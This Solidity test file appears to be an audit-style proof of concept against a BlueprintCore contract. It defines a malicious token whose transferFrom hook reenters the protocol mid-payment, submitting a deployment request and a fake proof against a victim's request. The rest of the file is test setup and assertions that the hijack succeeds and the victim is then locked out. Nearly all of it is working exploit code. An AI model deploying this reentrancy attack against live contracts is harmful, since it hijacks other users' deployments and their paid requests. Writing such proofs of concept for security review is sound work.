// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract MalToken_9018_L06_r1 {
    BlueprintCore public bp;
    bytes32 public vProj;
    bytes32 public vReq;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    bool public done;

    constructor(BlueprintCore _bp, bytes32 _p, bytes32 _r) {
        bp = _bp; vProj = _p; vReq = _r;
    }
    function mint(address to, uint256 a) external { balanceOf[to] += a; }
    function approve(address s, uint256 a) external returns (bool) {
        allowance[msg.sender][s] = a; return true;
    }
    function transferFrom(address from, address to, uint256 a) external returns (bool) {
        require(allowance[from][msg.sender] >= a, "allowance");
        require(balanceOf[from] >= a, "balance");
        if (!done) {
            done = true;
            // reentrant attack while createAgentWithToken is mid-payment
            bp.submitDeploymentRequest(vProj, vReq);
            bp.submitProofOfDeployment(vProj, vReq, "attacker-proof");
        }
        balanceOf[from] -= a; balanceOf[to] += a;
        return true;
    }
}

contract Exploit_9018_L06_r1 is ExhibitHarness {
    address victim = makeAddr("victim");
    address attacker = makeAddr("attacker");

    function _setupProtocol() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _victimCreatesAgent() private returns (bytes32 proj, bytes32 req) {
        proj = keccak256("victim-project");
        vm.prank(victim);
        req = blueprint.createAgentWithToken(
            proj, "victim-proposal", dummyAddress, "https://server", address(mockToken)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1); // owner must whitelist attacker's token as payment address
        _setupProtocol();
        (bytes32 vProj, bytes32 vReq) = _victimCreatesAgent();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // attacker deploys malicious token and gets it whitelisted (admin action)
        vm.prank(attacker);
        MalToken_9018_L06_r1 mal = new MalToken_9018_L06_r1(blueprint, vProj, vReq);
        _attacker(address(mal));
        blueprint.addPaymentAddress(address(mal));
        blueprint.setCreateAgentTokenCost(address(mal), 1e18);
        vm.prank(attacker);
        mal.mint(attacker, 10e18);
        vm.prank(attacker);
        mal.approve(address(blueprint), type(uint256).max);

        // probe: victim can update config before attack
        (bool okB,) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.updateWorkerDeploymentConfig.selector,
                address(mockToken), vProj, vReq, "victim-config"
            )
        );
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        _probe("victimUpdateBefore", address(blueprint), abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector,
            address(mockToken), vProj, vReq, "victim-config"));

        // attack: reentrant transferFrom hook fires during payment
        vm.prank(attacker);
        blueprint.createAgentWithToken(
            keccak256("attacker-project"), "attacker-proposal", dummyAddress, "https://server", address(mal)
        );

        // assert hijack happened
        (BlueprintCore.Status st, address worker) = blueprint.requestDeploymentStatus(vReq);
        assertTrue(worker == address(mal), "no hijack");
        assertTrue(st == BlueprintCore.Status.GeneratedProof, "no proof hijack");

        // probe: fresh victim update after attack must now be blocked (harmful outcome)
        _probe("victimUpdateBefore", address(blueprint), abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector,
            address(mockToken), vProj, vReq, "victim-config2"));

        // direct assert of harm: victim update should revert
        vm.prank(victim);
        try blueprint.updateWorkerDeploymentConfig(address(mockToken), vProj, vReq, "victim-config3") {
            assertTrue(false, "victim still able to update: no impact");
        } catch {
            assertTrue(true, "victim blocked");
        }
    }
}
